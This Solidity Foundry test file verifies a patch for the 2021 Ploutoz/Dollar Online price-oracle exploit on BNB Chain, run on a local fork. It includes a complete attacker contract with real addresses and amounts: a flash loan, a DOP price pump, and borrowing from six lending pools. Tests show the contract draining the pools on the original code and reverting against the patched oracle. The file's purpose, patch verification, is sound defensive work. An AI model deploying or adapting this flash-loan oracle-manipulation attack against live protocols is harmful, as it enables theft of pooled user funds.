// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Ploutoz / Dollar Online (DOP) exploit (BSC, November 2021).
//
// The fix (patch/fix.diff): the DOP price feed (PancakeOracle 0xA41BF8…) already reads
// blockTimestampLast from the Twindex DOP/BUSD pair in latestAnswer(); it now reverts if the
// pair's reserves were updated in the current block, so a lending pool never values DOP at a
// spot price pumped earlier in the same transaction. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/PancakeOracle.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2021-11-Ploutoz_exp --match-path test/Ploutoz_patch.sol -vv

interface IERC20Lite {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLite {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IRouterLite {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface ILoanTokenLite {
    function borrow(
        bytes32 loanId,
        uint256 withdrawAmount,
        uint256 initialLoanDuration,
        uint256 collateralTokenSent,
        address collateralTokenAddress,
        address borrower,
        address receiver,
        bytes memory data
    ) external payable;

    function loanTokenAddress() external view returns (address);
}

interface IFeedLite {
    function latestAnswer() external view returns (uint256);
}

address constant PANCAKE_FLASH_PAIR = 0x58F876857a02D6762E0101bb5C46A8c1ED44Dc16; // BUSD flash-loan source
address constant TWINDEX_ROUTER = 0x6B011d0d53b0Da6ace2a3F436Fd197A4E35f47EF;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant TWINDEX_DOP_BUSD = 0xC789F6C658809eED4d1769a46fc7BCe5dbB8316E; // oracle source (token0 = DOP)
address constant DOP_FEED = 0xA41BF81be90fe9666CD566A80c85871f41529aed; // PancakeOracle (patched)

address constant pCAKE = 0x539Ff593840387439196721cB2Ce5a94051DAEB6;
address constant pDOLLY = 0xD90EFadeA37a6dB7f6EAC73cC9627Ca87aC7F705;
address constant pWETH = 0xBfA0eD8a55D0d83eD92a9A96c35D59a54D238872;
address constant pBTCB = 0x1EF256E054C838B0C5a544149459C7F719Ff7A8d;
address constant pUSDT = 0x1a66C619943280Df31d1F466ADa5BC4fb9F19117;
address constant pBUSD = 0x27b6031E9cbB9a383ACf2f7d7168Ba052ccaeCfb;

address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant DOP = 0x844FA82f1E54824655470970F7004Dd90546bB28;
address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;

/// The DeFiHackLabs attack from test/Ploutoz_exp.sol (same calls, same constants), moved into
/// its own contract so it can run against both versions.
contract PloutozAttacker {
    function run() external {
        IERC20Lite(DOP).approve(pCAKE, type(uint256).max);
        IERC20Lite(DOP).approve(pDOLLY, type(uint256).max);
        IERC20Lite(DOP).approve(pWETH, type(uint256).max);
        IERC20Lite(DOP).approve(pBTCB, type(uint256).max);
        IERC20Lite(DOP).approve(pUSDT, type(uint256).max);
        IERC20Lite(DOP).approve(pBUSD, type(uint256).max);

        IPairLite(PANCAKE_FLASH_PAIR).swap(0, 1_000_400.0 ether, address(this), "X");

        _swapLoanedTokenToStable(pCAKE);
        _swapLoanedTokenToStable(pDOLLY);
        _swapLoanedTokenToStable(pWETH);
        _swapLoanedTokenToStable(pBTCB);
        _swapLoanedTokenToStable(pUSDT);
    }

    function pancakeCall(address, uint256, uint256, bytes memory) external {
        // Pump the price of DOP in both pairs.
        _swap(BUSD, DOP, 1_000_000 ether, TWINDEX_ROUTER);
        _swap(BUSD, DOP, 400 ether, PANCAKE_ROUTER);

        // Borrow against a few DOP valued at the pumped price.
        _borrow(pCAKE, 85 ether, 50 ether);
        _borrow(pDOLLY, 18_000 ether, 500.0 ether);
        _borrow(pWETH, 18 ether, 1900 ether);
        _borrow(pBTCB, 1.6 ether, 2000 ether);
        _borrow(pUSDT, 89_000 ether, 2000 ether);
        _borrow(pBUSD, 90_000 ether, 2000 ether);

        // Swap enough DOP back to repay the flash loan, then repay it.
        _swap(DOP, BUSD, 570_625_638_619_593_832_545_805, TWINDEX_ROUTER);
        IERC20Lite(BUSD).transfer(PANCAKE_FLASH_PAIR, 1_002_951.02 ether);
    }

    function _swapLoanedTokenToStable(address lToken) internal {
        address assetIn = ILoanTokenLite(lToken).loanTokenAddress();
        _swap(assetIn, BUSD, IERC20Lite(assetIn).balanceOf(address(this)), PANCAKE_ROUTER);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn, address router) internal {
        if (amountIn == 0) return;
        IERC20Lite(tokenIn).approve(router, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        IRouterLite(router).swapExactTokensForTokens(amountIn, 0, path, address(this), block.timestamp);
    }

    function _borrow(address pool, uint256 withdrawAmount, uint256 collateral) internal {
        ILoanTokenLite(pool).borrow(bytes32(0), withdrawAmount, 7200, collateral, DOP, address(this), address(this), "");
    }
}

contract PloutozPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa41bf81be90fe9666cd566a80c85871f41529aed.hex";
    address[6] internal pools = [pCAKE, pDOLLY, pWETH, pBTCB, pUSDT, pBUSD];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 12_886_415);
        vm.label(DOP_FEED, "DOP PancakeOracle");
        vm.label(TWINDEX_DOP_BUSD, "Twindex DOP/BUSD");
        vm.label(PANCAKE_FLASH_PAIR, "Pancake BUSD flash pair");
    }

    function _applyPatch() internal {
        vm.etch(DOP_FEED, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _poolReserves() internal view returns (uint256[6] memory r) {
        for (uint256 i; i < 6; i++) {
            r[i] = IERC20Lite(ILoanTokenLite(pools[i]).loanTokenAddress()).balanceOf(pools[i]);
        }
    }

    /// Control: on the original code the attack nets 330,710.47 BUSD and empties the pools.
    function test_vulnerable_exploitDrainsPools() public {
        uint256[6] memory before = _poolReserves();
        PloutozAttacker attacker = new PloutozAttacker();
        attacker.run();
        uint256[6] memory afterR = _poolReserves();

        uint256 profit = IERC20Lite(BUSD).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pCAKE CAKE before", before[0], 18);
        emit log_named_decimal_uint("vulnerable: pCAKE CAKE after", afterR[0], 18);
        emit log_named_decimal_uint("vulnerable: pBUSD BUSD before", before[5], 18);
        emit log_named_decimal_uint("vulnerable: pBUSD BUSD after", afterR[5], 18);
        assertEq(profit, 330_710_465_786_434_363_679_318, "attack nets 330,710.47 BUSD");
        assertGe(before[0] - afterR[0], 85 ether, "85 CAKE borrowed against 50 DOP");
        assertGe(before[5] - afterR[5], 90_000 ether, "90,000 BUSD borrowed against 2,000 DOP");
    }

    /// The same attack against the patched feed reverts on the first borrow; nothing changes hands.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[6] memory before = _poolReserves();
        (uint112 r0Before, uint112 r1Before,) = IPairLite(TWINDEX_DOP_BUSD).getReserves();

        PloutozAttacker attacker = new PloutozAttacker();
        vm.expectRevert(bytes("PancakeOracle: reserves changed in this block"));
        attacker.run();

        uint256[6] memory afterR = _poolReserves();
        (uint112 r0After, uint112 r1After,) = IPairLite(TWINDEX_DOP_BUSD).getReserves();
        emit log_named_decimal_uint("patched: attacker BUSD", IERC20Lite(BUSD).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pCAKE CAKE", afterR[0], 18);
        emit log_named_decimal_uint("patched: pBUSD BUSD", afterR[5], 18);
        assertEq(IERC20Lite(BUSD).balanceOf(address(attacker)), 0, "attacker gains nothing");
        for (uint256 i; i < 6; i++) {
            assertEq(afterR[i], before[i], "every pool keeps its underlying");
        }
        assertEq(r0After, r0Before, "Twindex DOP reserve unchanged");
        assertEq(r1After, r1Before, "Twindex BUSD reserve unchanged");
    }

    /// In a later block, with untouched reserves, the patched feed returns the same spot price as
    /// the original and an honest DOP-collateralised borrow sized at that price goes through.
    function test_patched_honestBorrowStillWorks() public {
        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);
        uint256 originalPrice = IFeedLite(DOP_FEED).latestAnswer();
        _applyPatch();
        uint256 patchedPrice = IFeedLite(DOP_FEED).latestAnswer();
        (uint112 rDop, uint112 rBusd,) = IPairLite(TWINDEX_DOP_BUSD).getReserves();
        emit log_named_decimal_uint("honest: DOP price (BUSD)", patchedPrice, 18);
        assertEq(patchedPrice, originalPrice, "same price as the original feed");
        assertEq(patchedPrice, uint256(rBusd) * 1e18 / uint256(rDop), "price = BUSD reserve / DOP reserve");

        address alice = makeAddr("alice");
        deal(DOP, alice, 20_000 ether); // ~840 BUSD of DOP at the honest ~0.042 BUSD/DOP
        uint256 poolCakeBefore = IERC20Lite(CAKE).balanceOf(pCAKE);
        vm.startPrank(alice);
        IERC20Lite(DOP).approve(pCAKE, type(uint256).max);
        ILoanTokenLite(pCAKE).borrow(bytes32(0), 1 ether, 7200, 20_000 ether, DOP, alice, alice, "");
        vm.stopPrank();

        emit log_named_decimal_uint("honest: CAKE borrowed", IERC20Lite(CAKE).balanceOf(alice), 18);
        assertEq(IERC20Lite(CAKE).balanceOf(alice), 1 ether, "alice borrowed 1 CAKE");
        // The pool also sends the loan's prepaid interest to the protocol, so it pays out slightly more.
        assertGe(poolCakeBefore - IERC20Lite(CAKE).balanceOf(pCAKE), 1 ether, "pool paid out the 1 CAKE");
        assertEq(IERC20Lite(DOP).balanceOf(alice), 0, "collateral posted");
    }

    /// The guard is what bites: the feed refuses a price right after any swap on the pair in the
    /// same block, and prices again one block later.
    function test_patched_sameBlockSwapRejected() public {
        _applyPatch();
        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);

        address trader = makeAddr("trader");
        deal(BUSD, trader, 100 ether);
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = DOP;
        vm.startPrank(trader);
        IERC20Lite(BUSD).approve(TWINDEX_ROUTER, type(uint256).max);
        IRouterLite(TWINDEX_ROUTER).swapExactTokensForTokens(100 ether, 0, path, trader, block.timestamp);
        vm.stopPrank();

        vm.expectRevert(bytes("PancakeOracle: reserves changed in this block"));
        IFeedLite(DOP_FEED).latestAnswer();

        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);
        (uint112 rDop, uint112 rBusd,) = IPairLite(TWINDEX_DOP_BUSD).getReserves();
        assertEq(IFeedLite(DOP_FEED).latestAnswer(), uint256(rBusd) * 1e18 / uint256(rDop), "priced in the next block");
    }
}
